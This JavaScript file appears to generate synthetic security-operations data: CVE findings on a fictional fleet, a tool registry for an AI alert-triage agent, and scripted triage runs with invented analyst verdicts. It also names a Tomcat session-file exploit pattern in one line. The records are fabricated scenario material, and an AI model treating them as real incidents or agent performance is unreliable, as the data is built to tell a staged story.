exceptions.sort((a, b) => a.exception_id.localeCompare(b.exception_id));

// ---------------------------------------------------------------- Findings

const findings = [];
let nextFinding = 700001;
function addFinding(asset, cve, product, firstSeen, fixedAt, status) {
  const row = {
    finding_id: `VF-${nextFinding++}`,
    asset_id: asset.asset_id,
    cve_id: cve,
    product,
    severity: KEV.has(cve) ? "critical" : (CVE_BAND.get(cve) ?? "medium"),
    first_seen_at: firstSeen,
    fixed_at: fixedAt ?? "",
    status: status ?? (fixedAt ? "remediated" : "open"),
    scanner: r.pick(["credentialed", "credentialed", "agent"]),
  };
  findings.push(row);
  return row;
}
// What the fleets on the hero's detection were exposed to, and until when.
const WIKI_FIXED = "2024-02-13T06:30:00Z",
  EDI_FIXED = "2026-07-20T22:10:00Z";
for (const a of wiki)
  addFinding(
    a,
    "CVE-2023-22527",
    "Confluence Data Center 8.5.3",
    "2024-01-22T04:10:00Z",
    WIKI_FIXED,
  );
// portal-prd-03 and -04 were rebuilt on 9.0.104 after INC-2026-0147. The rate
// engine freeze has kept -01 and -02 on 9.0.98.
portal.forEach((a, i) =>
  addFinding(
    a,
    "CVE-2025-24813",
    "Apache Tomcat 9.0.98",
    "2025-03-18T03:40:00Z",
    i >= 2 ? "2026-09-11T14:20:00Z" : undefined,
  ),
);
for (const a of edi)
  addFinding(
    a,
    "CVE-2023-46604",
    "Apache ActiveMQ 5.18.2",
    "2023-11-06T02:55:00Z",
    EDI_FIXED,
  );
// Build agents carry an old log4j-core in their dependency caches, as they do.
for (const a of ciAgents)
  addFinding(
    a,
    "CVE-2021-44228",
    "log4j-core 2.14.1 (dependency cache)",
    "2021-12-14T03:00:00Z",
    undefined,
    "accepted_risk",
  );
for (const a of ciControllers)
  addFinding(
    a,
    "CVE-2024-23897",
    "Jenkins 2.426.2",
    "2024-01-29T03:00:00Z",
    "2024-02-20T21:00:00Z",
  );
const mq = internal.filter((a) => a.hostname.startsWith("erp-mq"));
for (const a of mq)
  addFinding(
    a,
    "CVE-2023-46604",
    "Apache ActiveMQ 5.18.2",
    "2023-11-06T02:55:00Z",
  );
const intranet = internal.filter((a) => a.hostname.startsWith("intranet"));
for (const a of [...intranet, ...stagingApps])
  addFinding(
    a,
    "CVE-2025-24813",
    "Apache Tomcat 9.0.98",
    "2025-03-18T03:40:00Z",
  );

const POOLS = {
  internet_facing_app: [
    "Apache Tomcat",
    "nginx",
    "OpenSSH",
    "OpenSSL",
    "Linux Kernel",
  ],
  internal_app: [
    "Apache Tomcat",
    "PostgreSQL",
    "OpenSSH",
    "OpenSSL",
    "Linux Kernel",
    "Oracle Java SE",
  ],
  ci_runner: ["Jenkins", "OpenSSH", "Linux Kernel", "Oracle Java SE"],
  db_server: ["PostgreSQL", "OpenSSH", "Linux Kernel"],
  domain_controller: ["Microsoft Windows Server 2022"],
  file_server: ["Microsoft Windows Server 2022"],
  jump_host: ["Microsoft Windows Server 2022"],
  security_tooling: ["OpenSSH", "Linux Kernel"],
  network_appliance: ["OpenSSH", "OpenSSL"],
  workstation: ["Microsoft Edge", "Oracle Java SE"],
};
function randomFindings(asset, n) {
  for (let i = 0; i < n; i++) {
    const product = r.pick(POOLS[asset.asset_class]),
      pool = CVE_POOL[product] || [];
    if (!pool.length) continue;
    const seen = stamp(
      between("2025-01-10", "2026-10-25"),
      r.int(1, 5),
      r.int(0, 59),
    );
    const fixed = r.bool(0.62)
      ? plusSeconds(seen, r.int(3, 120) * 86400)
      : undefined;
    const clipped =
      fixed && fixed > `${SCENARIO}T00:00:00Z` ? undefined : fixed;
    // A scanner finds a CVE only once it's published, and once per host. It's
    // mostly one from the two years before: older ones the host's build has.
    const held = new Set(
      findings
        .filter((f) => f.asset_id === asset.asset_id)
        .map((f) => f.cve_id),
    );
    const published = pool.filter(
      (c) => c.published <= seen && !held.has(c.cve),
    );
    const recent = published.filter((c) => c.published >= addDays(seen, -730));
    const eligible = recent.length ? recent : published;
    if (!eligible.length) {
      // Nothing new to find: no finding, but the draws it would have made (the
      // CVE, the status and the scanner) stay, so later draws don't move.
      r.next();
      if (!clipped) r.next();
      r.next();
      continue;
    }
    addFinding(
      asset,
      r.pick(eligible).cve,
      product,
      seen,
      clipped,
      clipped ? undefined : r.bool(0.08) ? "accepted_risk" : "open",
    );
  }
}
for (const a of assets) {
  const n =
    a.asset_class === "workstation"
      ? r.int(0, 2)
      : a.asset_class === "network_appliance"
        ? r.int(0, 3)
        : r.int(2, 8);
  randomFindings(a, n);
}
findings.sort((a, b) => a.finding_id.localeCompare(b.finding_id));

// ---------------------------------------------------------------- Runs: shape

const AGENT_VERSIONS = [
  ["2026-03-31", "2.3.4", "triage-v11"],
  ["2026-06-30", "2.3.9", "triage-v12"],
  ["2026-09-21", "2.4.0", "triage-v14"],
  ["9999-12-31", "2.5.0", "triage-v16"],
];
const versionAt = (date) => AGENT_VERSIONS.find(([until]) => date <= until);

const MEAN_SECONDS = {
  asset_lookup: 3,
  identity_lookup: 4,
  exception_lookup: 6,
  change_calendar_lookup: 8,
  edr_process_tree: 11,
  dns_log_search: 29,
  mail_trace: 27,
  auth_log_search: 34,
  web_access_log_search: 38,
  netflow_search: 46,
  edr_file_timeline: 52,
  ti_reputation_lookup: 184,
  release_manifest_diff: 330,
  sandbox_detonate: 410,
  yara_sweep: 1860,
  ask_owner: 5400,
};
const TOKENS = {
  ti_reputation_lookup: [3200, 7400],
  edr_process_tree: [900, 2400],
  edr_file_timeline: [1800, 4200],
  web_access_log_search: [1600, 3800],
  release_manifest_diff: [1200, 2600],
  yara_sweep: [900, 2600],
  ask_owner: [500, 1100],
};

// The harness's tool registry.
const agentTools = [
  [
    "edr_process_tree",
    "edr",
    "Reads a process's ancestors and children and their command lines from the EDR.",
    "pid from alert, depth=4",
    "2025-06-16",
  ],
  [
    "edr_file_timeline",
    "edr",
    "Lists file writes on a host from the EDR, by path and time. Each file's time is the modification time the filesystem reports.",
    "paths=webapps,work,temp since=-24h",
    "2025-06-16",
  ],
  [
    "web_access_log_search",
    "log",
    "Searches the web access logs the SIEM holds for a host, by time window and method.",
    "window=-15m..+1m method=all",
    "2025-06-16",
  ],
  [
    "ti_reputation_lookup",
    "intel",
    "Looks up an address, domain or hash in four commercial reputation sources.",
    "sources=4",
    "2025-06-16",
  ],
  [
    "exception_lookup",
    "register",
    "Looks a detection up in the known-benign register.",
    "detection from alert",
    "2025-06-16",
  ],
  [
    "change_calendar_lookup",
    "itsm",
    "Finds approved changes that cover a host in a time window.",
    "window=-2h..+2h",
    "2025-06-16",
  ],
  [
    "yara_sweep",
    "edr",
    "Runs a YARA ruleset across a host's application folders.",
    "scope=full ruleset=webshells-2026",
    "2025-06-16",
  ],
  [
    "release_manifest_diff",
    "deploy",
    "Hashes a host's deployed application files and job scripts and compares them with the signed manifest of its release. Holds a read lock on the deploy folder while it runs.",
    "manifest=current",
    "2025-11-03",
  ],
  [
    "ask_owner",
    "chat",
    "Asks an asset's owner in chat and waits for a reply.",
    "timeout=10m",
    "2025-06-16",
  ],
  [
    "asset_lookup",
    "cmdb",
    "Reads a host's record from the CMDB.",
    "host from alert",
    "2025-06-16",
  ],
  [
    "identity_lookup",
    "idp",
    "Reads an account from the identity provider.",
    "account from alert",
    "2025-06-16",
  ],
  [
    "auth_log_search",
    "log",
    "Searches sign-in logs by account or source.",
    "window=-24h",
    "2025-06-16",
  ],
  [
    "netflow_search",
    "log",
    "Searches flow records by host.",
    "window=-1h",
    "2025-06-16",
  ],
  [
    "dns_log_search",
    "log",
    "Searches DNS logs by host.",
    "window=-1h",
    "2025-06-16",
  ],
  [
    "mail_trace",
    "email",
    "Traces a message through the mail gateway.",
    "message from alert",
    "2025-08-04",
  ],
  [
    "sandbox_detonate",
    "sandbox",
    "Runs a sample in the sandbox and reports what it did.",
    "wait=5m",
    "2025-08-04",
  ],
].map(([tool, category, description, default_params, added_on]) => ({
  tool,
  category,
  description,
  default_params,
  owner_identity_id: TEAM.emeka.id,
  added_on,
}));

const internalIp = () =>
  `10.${r.int(16, 40)}.${r.int(0, 255)}.${r.int(2, 254)}`;
// Documentation ranges (RFC 5737), so no real address is accused of anything.
const externalIp = () =>
  r.bool(0.5) ? `203.0.113.${r.int(2, 254)}` : `198.51.100.${r.int(2, 254)}`;

function stepWords(tool, ctx, result) {
  const h = ctx.hostname;
  const decisive = result === "decisive",
    nothing = result === "nothing";
  switch (tool) {
    case "web_access_log_search":
      return [
        ctx.tightWindow
          ? `host=${h} window=-120s..+10s method=POST,PUT`
          : `host=${h} window=-15m..+1m method=all`,
        ctx.blind
          ? "0 matching requests in window"
          : nothing
            ? "0 matching requests in window"
            : decisive && ctx.malicious
              ? `${ctx.exploit ?? "POST to a vulnerable endpoint"} 200 from ${ctx.src} ${r.int(1, 4)}s before spawn`
              : decisive
                ? `${ctx.benignRequest ?? "POST /export/pdf 200"} from an SSO session ${r.int(1, 6)}s before spawn`
                : `${r.int(3, 60)} requests in window, none to an admin or upload path`,
      ];
    case "edr_file_timeline":
      return [
        `host=${h} paths=webapps,work,temp since=-24h`,
        nothing
          ? "no files written under the requested paths"
          : decisive && ctx.malicious
            ? `java wrote ${r.pick(["a .jsp under webapps", "a .session file under work", "a class file under temp"])} ${r.int(1, 8)}m before spawn`
            : decisive
              ? `only ${ctx.benignFile ?? "conversion temp files"} written; all removed by the same process`
              : `${r.int(2, 20)} files written, all by the application's own jobs`,
      ];
    case "edr_process_tree":
      return [
        `host=${h} pid=${r.int(1200, 64000)} depth=4`,
        decisive
          ? `${ctx.chain}: ${ctx.malicious ? "child has no known job behind it" : `child belongs to ${ctx.benignJob ?? "a scheduled application job"}`}`
          : `${ctx.chain}; tree stops at the JVM`,
      ];
    case "ti_reputation_lookup":
      return [
        `ioc=${ctx.dest ?? ctx.src ?? externalIp()} sources=4`,
        decisive
          ? ctx.malicious
            ? `${ctx.src} listed by 2 of 4 sources as scanning infrastructure`
            : `${ctx.src} is our own attack-surface scanner's registered range`
          : r.pick([
              "no reports in any source",
              "no reports in any source",
              "1 of 4 sources: low confidence, 300+ days old",
              "rate limited, retried; no reports",
            ]),
      ];
    case "exception_lookup":
      return [
        `detection=${ctx.detection} host=${h}`,
        ctx.exception
          ? `${ctx.exception} names ${ctx.detection}; class ${ctx.exceptionClass ?? ctx.assetClass}; live`
          : `no live exception for ${ctx.detection} on this class`,
      ];
    case "asset_lookup":
      return [
        `host=${h}`,
        `${ctx.assetClass}, ${ctx.criticality}, owner on file`,
      ];
    case "identity_lookup":
      return [
        `account=${ctx.account ?? "from alert"}`,
        decisive
          ? "account is expected for this activity"
          : "active; no recent changes",
      ];
    case "change_calendar_lookup":
      return [
        `host=${h} window=-2h..+2h`,
        decisive
          ? `change ${ctx.change ?? `CHG-${r.int(40000, 49999)}`} covers this host and time`
          : "no approved change for this host in window",
      ];
    case "yara_sweep":
      return [
        `host=${h} scope=full ruleset=webshells-2026`,
        decisive
          ? ctx.malicious
            ? "1 match under webapps"
            : "0 matches; application directories clean"
          : `0 matches after ${r.int(19, 41)}m`,
      ];
    case "release_manifest_diff":
      return [
        `host=${h} manifest=current`,
        decisive
          ? "differences against the release manifest"
          : "no differences against the release manifest",
      ];
    case "ask_owner":
      return [
        `owner of ${h}, via chat`,
        decisive
          ? "owner confirms the job is theirs"
          : r.pick([
              "no reply before timeout",
              "owner unsure; asks SOC to decide",
            ]),
      ];
    case "auth_log_search":
      return [
        `account=${ctx.account ?? "from alert"} window=-24h`,
        decisive
          ? ctx.malicious
            ? (ctx.authBad ??
              "sign-ins from an unfamiliar network, then repeated MFA prompts")
            : (ctx.authGood ?? "activity matches an approved admin session")
          : `${r.int(2, 40)} sign-ins; nothing unusual`,
      ];
    case "netflow_search":
      return [
        `host=${h} window=-1h`,
        decisive
          ? ctx.malicious
            ? `steady flows to ${externalIp()}`
            : `flows match ${ctx.netGood ?? "an approved SaaS tenant"}`
          : "no unusual destinations",
      ];
    case "dns_log_search":
      return [
        `host=${h} window=-1h`,
        decisive
          ? ctx.malicious
            ? "lookups for a newly registered domain"
            : `lookups match ${ctx.netGood ?? "an approved SaaS tenant"}`
          : "no unusual lookups",
      ];
    case "mail_trace":
      return [
        `message=${r.int(100000, 999999)}`,
        decisive
          ? ctx.malicious
            ? "sender domain 2 days old; 11 recipients; 2 clicks"
            : "newsletter from an approved sender"
          : "delivered; no other recipients",
      ];
    case "sandbox_detonate":
      return [
        `sample=${createHash("sha256").update(String(r.next())).digest("hex").slice(0, 16)}`,
        decisive
          ? ctx.malicious
            ? "drops a loader; beacons to a known path"
            : "benign document; no network"
          : "no behaviour in 5 minutes",
      ];
    default:
      throw new Error(`no words for ${tool}`);
  }
}

const alerts = [];
const runs = [];
const steps = [];
const cases = [];

function addAlert(a) {
  const d = detectionById.get(a.detection_id);
  const row = {
    alert_id: "",
    detection_id: a.detection_id,
    title: d.name,
    severity: a.severity ?? d.severity,
    fired_at: a.fired_at,
    asset_id: a.asset.asset_id,
    // The SIEM keeps hostnames as sensors report them.
    hostname: r.bool(0.08) ? a.asset.hostname.toUpperCase() : a.asset.hostname,
    identity_id: a.identity_id ?? "",
    process_chain: a.chain ?? "",
    command_line: a.command_line ?? "",
    src_ip: a.src ?? "",
    status: a.status ?? "closed",
    disposition: a.disposition ?? "",
    closed_at: a.closed_at ?? "",
    closed_by: a.closed_by ?? "",
    case_id: a.case_id ?? "",
  };
  alerts.push(row);
  return row;
}

const REVIEWERS = [
  TEAM.farah.id,
  TEAM.mateus.id,
  TEAM.callum.id,
  TEAM.priya.id,
];

/** One run on `alert`, from a plan of steps: [{tool, result}]. */
function addRun(alert, asset, plan) {
  const date = alert.fired_at.slice(0, 10);
  const [, agent_version, prompt_version] = versionAt(date);
  const started = plusSeconds(alert.fired_at, plan.startAfter ?? r.int(8, 40));
  const ctx = {
    hostname: asset.hostname,
    detection: alert.detection_id,
    chain: alert.process_chain || "process tree",
    src: alert.src_ip || undefined,
    assetClass: asset.asset_class,
    criticality: asset.criticality,
    malicious: plan.conclusion === "malicious" || plan.trueMalicious,
    exception: plan.exceptionShown ?? plan.cited_exception_id,
    exceptionClass: plan.exceptionClass,
    ...plan.words,
  };
  const run_id = `RUN-PENDING-${runs.length}`;
  let cursor = started,
    totalIn = 0,
    totalOut = 0,
    totalCost = 0;
  const rows = plan.steps.map((s, i) => {
    const duration_s = Math.max(
      1,
      Math.round(s.seconds ?? MEAN_SECONDS[s.tool] * r.between(0.62, 1.38)),
    );
    const [lo, hi] = TOKENS[s.tool] ?? [600, 2000];
    const tokens_in = r.int(lo, hi),
      tokens_out = r.int(90, 460),
      cost_usd = money(tokens_in * 3e-6 + tokens_out * 15e-6);
    const [input_summary, finding] =
      s.words ?? stepWords(s.tool, { ...ctx, ...(s.ctx ?? {}) }, s.result);
    const row = {
      step_id: "",
      run_id,
      step_no: i + 1,
      tool: s.tool,
      input_summary,
      finding,
      result: s.result,
      started_at: cursor,
      duration_s,
      tokens_in,
      tokens_out,
      cost_usd,
    };
    cursor = plusSeconds(cursor, duration_s + r.int(2, 9));
    totalIn += tokens_in;
    totalOut += tokens_out;
    totalCost += cost_usd;
    return row;
  });
  const reviewed = plan.human_verdict !== "unreviewed";
  const individual = reviewed && (plan.individual || !plan.closed_by_agent);
  const verdict_at = plan.verdict_at
    ? plan.verdict_at
    : individual
      ? plusSeconds(cursor, r.int(1800, 86400))
      : "";
  const run = {
    run_id,
    alert_id: "",
    alert_ref: alert,
    asset_ref: asset,
    detection_id: alert.detection_id,
    agent_version,
    prompt_version,
    triggered_by: "alert_opened",
    started_at: started,
    ended_at: cursor,
    duration_s: Math.round((new Date(cursor) - new Date(started)) / 1000),
    step_count: rows.length,
    tokens_in: totalIn + r.int(800, 2400),
    tokens_out: totalOut + r.int(200, 700),
    cost_usd: money(totalCost + r.between(0.01, 0.04)),
    conclusion: plan.conclusion,
    confidence: plan.confidence ?? money(r.between(0.61, 0.97)),
    root_cause: plan.root_cause,
    recommended_action:
      plan.recommended_action ??
      (plan.conclusion === "benign" ? "close" : "escalate"),
    closed_by_agent: !!plan.closed_by_agent,
    cited_exception_id: plan.cited_exception_id ?? null,
    human_verdict: plan.human_verdict,
    human_disposition: reviewed ? plan.human_disposition : null,
    verdict_by: reviewed
      ? (plan.verdict_by ?? (individual ? r.pick(REVIEWERS) : null))
      : null,
    verdict_at: verdict_at || null,
    verdict_comment: plan.verdict_comment ?? null,
    tag: plan.tag,
    family: !!plan.family,
    individual,
    rows,
  };
  runs.push(run);
  steps.push(...rows);
  return run;
}
const byTag = {};
const tagged = (tag, run) => {
  assert(!byTag[tag], `two runs tagged ${tag}`);
  byTag[tag] = run;
  return run;
};

// ---------------------------------------------------------------- Runs: the family

// The runs on alerts like the hero alert: the same current ATT&CK technique
// (T1505.003, through T1100's revocation for the old rule), an internet-facing
// application, and the same process chain, java>sh>curl. Off-schedule re-runs of
// a scheduled job: carrier-sync.sh on the Partner Portal, geo-refresh.sh on
// tracking. Read by count, they say one thing: the process tree settles these.
const W = "web_access_log_search",
  F = "edr_file_timeline",
  T = "edr_process_tree",
  I = "ti_reputation_lookup",
  X = "exception_lookup",
  C = "change_calendar_lookup",
  M = "release_manifest_diff";

const FAMILY_CHAIN = "java>sh>curl";
const CARRIERS = ["BLTC", "HANZ", "NRTH", "IBER", "SCAN", "ADRI"];
const REGIONS = ["benelux", "iberia", "nordics", "baltics"];
const MEMO_DAY = "2026-09-22";
const CUTOVER = "2026-10-26T19:30:00Z";
const detectionAt = (date) => (date <= "2026-05-31" ? "DET-0117" : "DET-0412");
const exceptionAt = (date) => (date <= "2026-05-31" ? "EXC-0021" : "EXC-0047");
function jobOf(asset) {
  if (asset.hostname.startsWith("portal")) {
    const carrier = r.pick(CARRIERS);
    return {
      command_line: `sh /opt/portal/bin/carrier-sync.sh --carrier ${carrier}`,
      benignJob: "carrier-sync.sh, a scheduled application job",
      dest: `rates.${carrier.toLowerCase()}.carrier.example`,
      account: "svc-tomcat-portal",
      root_cause: "scheduled_job",
    };
  }
  const region = r.pick(REGIONS);
  return {
    command_line: `sh /opt/track/bin/geo-refresh.sh --region ${region}`,
    benignJob: "geo-refresh.sh, a scheduled application job",
    dest: `polygons.${region}.mapdata.example`,
    account: "svc-tracking",
    root_cause: "scheduled_job",
  };
}

// One spec a run: when, where, which steps, how it ended. `at` pins a named run.
const familySpecs = [];
const fam = (n, spec) => {
  for (let i = 0; i < n; i++) familySpecs.push({ ...spec });
};
// The process tree first, and decisive.
fam(47, { first: T });
// Named: each has a document about it.
const NAMED_FAMILY = [
  {
    tag: "old_t1",
    first: T,
    host: "portal-prd-02",
    at: "2026-02-11T15:07:44Z",
    individual: true,
    by: "priya",
    confidence: 0.91,
  },
  {
    tag: "handrun",
    first: T,
    host: "portal-prd-01",
    at: "2026-07-22T10:44:18Z",
    overturned:
      "Not the job: an engineer ran the script by hand over SSH to replay a carrier file. Harmless.",
    by: "callum",
    individual: true,
  },
  {
    tag: "track1",
    first: T,
    host: "track-prd-03",
    at: "2026-05-05T09:31:02Z",
    individual: true,
    by: "priya",
  },
  {
    tag: "m_after",
    first: T,
    host: "portal-prd-03",
    at: "2026-09-17T13:12:30Z",
    individual: true,
    by: "farah",
    extra: [F, M],
    confidence: 0.9,
  },
  {
    tag: "zero_w3",
    first: T,
    host: "portal-prd-03",
    at: "2026-10-29T01:48:51Z",
    extra: [W],
  },
  {
    tag: "zero_w",
    first: T,
    host: "portal-prd-02",
    at: "2026-10-29T03:22:10Z",
    extra: [W],
    confidence: 0.94,
  },
  {
    tag: "zero_w2",
    first: T,
    host: "portal-prd-01",
    at: "2026-10-31T16:05:33Z",
    extra: [W],
    confidence: 0.92,
  },
];
// A tree that stopped at the JVM: the sensor lost the parent.
fam(2, { first: T, weak: "calendar" });
fam(3, { first: T, weak: "unknown" });
// Reputation first, then the tree.
fam(6, { first: I });
NAMED_FAMILY.push({
  tag: "repcost",
  first: I,
  host: "portal-prd-02",
  at: "2026-08-19T11:26:40Z",
  individual: true,
  by: "callum",
  repSeconds: 220,
});
fam(1, {
  first: I,
  overturned:
    "Agent read a resend that ops had on hold. Harmless, but not what it said.",
  individual: true,
  by: "farah",
});
// The access log first, then the tree.
fam(4, { first: W });
NAMED_FAMILY.push({
  tag: "blocked",
  first: W,
  host: "portal-prd-03",
  at: "2026-06-17T11:32:08Z",
  malicious: true,
  by: "farah",
});
// The file timeline first, which is scored as nothing, then the tree.
fam(2, { first: F });
NAMED_FAMILY.push({
  tag: "f_narr",
  first: F,
  host: "portal-prd-03",
  at: "2026-10-06T14:20:17Z",
  individual: true,
  by: "farah",
  confidence: 0.91,
});
// The register first.
fam(1, {
  first: X,
  closesOnException: true,
  host: "portal-prd-03",
  at: "2026-07-09T08:15:44Z",
});
fam(2, { first: X });
familySpecs.push(...NAMED_FAMILY);

// Hosts: mostly the portal pool. Dates: spread over the year, with the named ones
// pinned, and none near the dates the documents tell a story about.
const spread = (i, n) => {
  const from = new Date("2026-01-14T00:00:00Z").getTime(),
    to = new Date("2026-10-30T00:00:00Z").getTime();
  return new Date(from + ((i + r.next()) / n) * (to - from))
    .toISOString()
    .slice(0, 10);
};
const unpinned = r.shuffle(familySpecs.filter((s) => !s.at));
unpinned.forEach((s, i) => {
  let date = spread(i, unpinned.length);
  if (date === "2026-09-08") date = "2026-09-07";
  s.at = stamp(date, r.int(6, 22), r.int(0, 59), r.int(0, 59));
  s.host = r.bool(0.88)
    ? portal[r.int(0, portal.length - 1)].hostname
    : track[r.int(0, track.length - 1)].hostname;
});
// A few of those were read by someone.
unpinned
  .filter((s) => s.first === T && !s.weak && s.at > "2026-03-20")
  .slice(0, 5)
  .forEach((s) => {
    s.individual = true;
    s.by = "farah";
  });
// Later steps, as the prompts of the day asked for them.
const later = unpinned.filter((s) => s.first === T && !s.weak);
later.slice(5, 10).forEach((s) => (s.extra = [F]));
later.slice(5, 7).forEach((s) => (s.extra = [F, M]));
later.slice(10, 22).forEach((s) => (s.extra = [I]));
later.slice(22, 34).forEach((s) => (s.extra = [W]));

function buildFamilyRun(s) {
  const asset = assetByHost.get(s.host);
  const date = s.at.slice(0, 10);
  const detection_id = detectionAt(date);
  const job = jobOf(asset);
  const closed = !s.malicious && !(s.weak === "unknown");
  const closeAfter = r.int(35, 300);
  const alert = addAlert({
    detection_id,
    asset,
    fired_at: s.at,
    identity_id: svc(job.account),
    chain: FAMILY_CHAIN,
    command_line: job.command_line,
    disposition: s.malicious
      ? "true_positive"
      : s.weak === "unknown"
        ? "benign_true_positive"
        : "benign_true_positive",
    closed_at: plusSeconds(s.at, closed ? closeAfter : r.int(7200, 90000)),
    closed_by: closed ? "triage-agent" : "analyst",
    src: s.malicious ? "203.0.113.77" : "",
  });
  const blind =
    asset.fronted_by === "edge-gw-02" && s.at > CUTOVER ? { blind: true } : {};
  const exception = exceptionAt(date);
  const appliesTo = asset.asset_class === "internet_facing_app";
  const plan = [];
  if (s.first === T) {
    plan.push({ tool: T, result: s.weak ? "supporting" : "decisive" });
    if (s.weak === "calendar") plan.push({ tool: C, result: "decisive" });
    if (s.weak === "unknown")
      plan.push(
        { tool: W, result: "supporting" },
        { tool: F, result: "nothing" },
      );
  } else if (s.first === I) {
    plan.push(
      { tool: I, result: "nothing", seconds: s.repSeconds },
      { tool: T, result: "decisive" },
    );
  } else if (s.first === W) {
    if (s.malicious)
      plan.push(
        {
          tool: W,
          result: "decisive",
          ctx: {
            tightWindow: true,
            exploit:
              "partial PUT to a .session path, then a GET with that JSESSIONID,",
          },
        },
        { tool: T, result: "supporting" },
      );
    else
      plan.push(
        { tool: W, result: r.bool(0.5) ? "nothing" : "supporting", ctx: blind },
        { tool: T, result: "decisive" },
      );
  } else if (s.first === F) {
    plan.push({ tool: F, result: "nothing" }, { tool: T, result: "decisive" });
  } else if (s.first === X) {
    plan.push({
      tool: X,
      result: s.closesOnException ? "decisive" : "supporting",
    });
    if (!s.closesOnException) plan.push({ tool: T, result: "decisive" });
  }
  for (const tool of s.extra ?? [])
    plan.push({
      tool,
      result: tool === W ? (blind.blind ? "nothing" : "supporting") : "nothing",
      ctx: tool === W ? blind : {},
    });
  const cites =
    !s.malicious &&
    appliesTo &&
    date < MEMO_DAY &&
    (s.first === X || r.bool(0.45));
  if (cites && s.first !== X && !s.weak)
    plan.splice(1, 0, { tool: X, result: "supporting" });
  const conclusion = s.malicious
    ? "malicious"
    : s.weak === "unknown"
      ? "inconclusive"
      : "benign";
  const pendingMonday =
    closed && s.at > "2026-10-26T07:50:00Z" && !s.individual;
  const verdict = s.overturned
    ? "overturned"
    : pendingMonday
      ? "unreviewed"
      : "confirmed";
  const run = addRun(alert, asset, {
    family: true,
    tag: s.tag ?? `family-${s.first}`,
    steps: plan,
    conclusion,
    trueMalicious: s.malicious,
    confidence:
      s.confidence ??
      (s.weak === "unknown"
        ? money(r.between(0.4, 0.6))
        : money(r.between(0.88, 0.97))),
    root_cause: s.malicious
      ? "exploit_blocked_at_egress"
      : s.weak === "unknown"
        ? "unknown"
        : s.weak === "calendar"
          ? "change_window"
          : job.root_cause,
    closed_by_agent: closed,
    cited_exception_id: cites ? exception : null,
    exceptionShown: appliesTo ? exception : null,
    exceptionClass: asset.asset_class,
    human_verdict: verdict,
    human_disposition: s.malicious ? "true_positive" : "benign_true_positive",
    individual: s.individual,
    verdict_by: s.by ? TEAM[s.by].id : undefined,
    verdict_comment: s.overturned,
    words: { benignJob: job.benignJob, dest: job.dest, chain: FAMILY_CHAIN },
  });
  if (s.tag) tagged(s.tag, run);
  return run;
}
familySpecs
  .slice()
  .sort((a, b) => a.at.localeCompare(b.at))
  .forEach(buildFamilyRun);

// The run that closed the first alert of INC-2026-0147. Its alert keeps the store's
// disposition, and its verdict came through with that week's others.
const SEV1_FIRED = "2026-09-08T02:14:31Z";
const sev1Alert = addAlert({
  detection_id: "DET-0412",
  asset: portal[3],
  fired_at: SEV1_FIRED,
  identity_id: svc("svc-tomcat-portal"),
  chain: FAMILY_CHAIN,
  command_line: "sh /opt/portal/bin/carrier-sync.sh --carrier IBER",
  disposition: "benign_true_positive",
  closed_at: "2026-09-08T02:15:26Z",
  closed_by: "triage-agent",
});
sev1Alert.hostname = "portal-prd-04";
tagged(
  "sev1",
  addRun(sev1Alert, portal[3], {
    family: true,
    tag: "sev1",
    startAfter: 9,
    steps: [
      { tool: T, result: "decisive", seconds: 11 },
      { tool: X, result: "supporting", seconds: 5 },
    ],
    conclusion: "benign",
    confidence: 0.93,
    root_cause: "scheduled_job",
    closed_by_agent: true,
    cited_exception_id: "EXC-0047",
    exceptionClass: "internet_facing_app",
    human_verdict: "confirmed",
    human_disposition: "benign_true_positive",
    words: {
      benignJob: "carrier-sync.sh, a scheduled application job",
      dest: "rates.iber.carrier.example",
      chain: FAMILY_CHAIN,
    },
  }),
);

// ---------------------------------------------------------------- Runs: others

// The same detections on other assets and chains, so that leaving out the asset
// class or the chain changes what the counts say.
const CHAINS = {
  document_conversion: ["java>sh>soffice", "java>sh>gs"],
  ops_thread_dump: ["java>bash>jstack"],
  monitoring_plugin: ["java>sh>df", "java>sh>nc"],
  known_benign_exception: ["java>sh>df", "java>sh>soffice", "java>sh>curl"],
};
const COMMANDS = {
  "java>sh>soffice":
    "sh -c soffice --headless --convert-to pdf /var/tmp/conv/in.docx",
  "java>sh>gs":
    "sh -c gs -q -sDEVICE=pdfwrite -o /var/tmp/conv/out.pdf /var/tmp/conv/in.ps",
  "java>bash>jstack": "bash -c jstack 2241",
  "java>sh>df": "sh -c df -kP /var/lib/app",
  "java>sh>nc": "sh -c nc -z -w2 localhost 8009",
  "java>sh>curl": "sh scripts/it-fixtures.sh",
};
const BENIGN_WORDS = {
  document_conversion: {
    benignRequest: "POST /export/pdf 200",
    benignFile: "conversion temp files",
    benignJob: "the PDF export job",
  },
  ops_thread_dump: {
    benignRequest: "GET /status 200",
    benignFile: "a thread dump in /var/tmp",
    benignJob: "an on-call engineer's sudo session",
  },
  monitoring_plugin: {
    benignRequest: "GET /plugins/health 200",
    benignFile: "plugin cache files",
    benignJob: "the monitoring plugin",
  },
};
function comparator({
  hosts,
  table,
  dates = ["2026-01-14", "2026-10-30"],
  cite,
  causes = ["document_conversion", "monitoring_plugin", "ops_thread_dump"],
}) {
  const plans = [];
  for (const [first, uses, hits] of table)
    for (let i = 0; i < uses; i++) plans.push({ first, hit: i < hits });
  r.shuffle(plans).forEach((p) => {
    const date = between(...dates);
    const detection_id = detectionAt(date);
    const asset = r.pick(hosts);
    const benignCause =
      p.first === X ? "known_benign_exception" : r.pick(causes);
    const chain = r.pick(CHAINS[benignCause]);
    const fired_at = stamp(date, r.int(0, 23), r.int(0, 59), r.int(0, 59));
    const excId = cite?.(detection_id);
    const closes = p.hit && (p.first !== X || !!excId);
    const verdict = p.hit
      ? "confirmed"
      : r.weighted({ confirmed: 7, unreviewed: 3 });
    const alert = addAlert({
      detection_id,
      asset,
      fired_at,
      identity_id: svc(
        asset.asset_class === "ci_runner" ? "svc-jenkins" : "svc-tomcat-portal",
      ),
      chain,
      command_line: COMMANDS[chain],
      disposition: "benign_true_positive",
      closed_at: plusSeconds(
        fired_at,
        closes ? r.int(35, 300) : r.int(120, 90000),
      ),
      closed_by: closes ? "triage-agent" : "analyst",
    });
    const stepsPlan = [
      { tool: p.first, result: p.hit ? "decisive" : "supporting" },
      ...(p.first === T
        ? []
        : r.bool(0.6)
          ? [{ tool: T, result: "supporting" }]
          : []),
      ...(p.first === I
        ? []
        : r.bool(0.5)
          ? [{ tool: I, result: "nothing" }]
          : []),
      ...(p.hit
        ? []
        : [
            {
              tool: r.pick([F === p.first ? W : F, C]),
              result: verdict === "confirmed" ? "decisive" : "supporting",
            },
          ]),
    ];
    addRun(alert, asset, {
